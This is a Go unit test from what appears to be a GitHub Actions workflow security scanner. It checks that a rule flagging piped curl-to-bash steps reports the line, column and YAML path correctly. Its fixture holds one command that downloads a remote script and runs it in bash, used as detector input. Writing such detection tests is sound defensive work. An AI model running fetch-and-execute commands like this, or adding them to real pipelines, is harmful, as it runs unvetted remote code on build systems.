/*
Copyright 2025 Hare Krishna Rai

Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

    http://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

package rules_test

import (
	"testing"

	"github.com/harekrishnarai/flowlyt/v2/pkg/rules"
)

func TestExecuteRulesPopulatesLocation(t *testing.T) {
	wf := makeWorkflow(t, `
name: Locations
on: push
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: curl https://example.com/install.sh | bash
`)

	findings, err := rules.NewRuleEngine(nil).ExecuteRules(wf, rules.StandardRules())
	if err != nil {
		t.Fatal(err)
	}

	var target *rules.Finding
	for i := range findings {
		if findings[i].RuleID == "MALICIOUS_CURL_PIPE_BASH" {
			target = &findings[i]
			break
		}
	}
	if target == nil {
		t.Fatalf("MALICIOUS_CURL_PIPE_BASH not reported: %+v", findings)
	}

	if target.Column == 0 {
		t.Error("Column was not populated from the matching line")
	}
	if target.EndColumn <= target.Column {
		t.Errorf("EndColumn = %d, want > Column %d", target.EndColumn, target.Column)
	}
	if got, want := target.YAMLPath, "jobs.build.steps[0].run"; got != want {
		t.Errorf("YAMLPath = %q, want %q", got, want)
	}
}
